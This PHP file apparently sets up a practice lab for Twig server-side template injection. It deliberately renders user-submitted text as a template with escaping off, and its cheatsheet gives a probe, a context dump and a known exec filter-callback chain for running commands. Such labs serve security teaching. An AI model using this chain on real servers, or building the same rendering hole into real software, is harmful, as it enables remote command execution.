<?php
require_once __DIR__ . '/vendor/autoload.php';

$title = 'SSTI Lab — Twig (PHP / Twig)';
$probe = '{{7*7}}';
$cheatsheet = <<<'EOT'
Probe:        {{7*7}}  -> 49
Dump:         {{_context}}
Chain (Twig): {{_self.env.registerUndefinedFilterCallback("exec")}}
              {{_self.env.getFilter("id")}}
EOT;

$loader = new \Twig\Loader\ArrayLoader([]);
$twig   = new \Twig\Environment($loader, ['autoescape' => false]);

$payload = $probe;
$result  = null;
$error   = null;

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $payload = $_POST['payload'] ?? '';
    try {
        $result = $twig->createTemplate($payload)->render([]);
    } catch (\Throwable $e) {
        $error = $e->getMessage();
    }
}
?>
<!DOCTYPE html>
<html><head><title><?= htmlspecialchars($title) ?></title></head><body>
<h1><?= htmlspecialchars($title) ?></h1>
<form method="POST">
  <textarea name="payload" rows="6" cols="80"><?= htmlspecialchars($payload) ?></textarea><br><br>
  <input type="submit" value="Render">
</form>
<?php if ($result !== null): ?>
<h2>Result</h2><pre><?= htmlspecialchars($result) ?></pre>
<?php elseif ($error !== null): ?>
<h2>Error</h2><pre><?= htmlspecialchars($error) ?></pre>
<?php endif; ?>
<hr><h2>Cheatsheet</h2><pre><?= htmlspecialchars($cheatsheet) ?></pre>
</body></html>
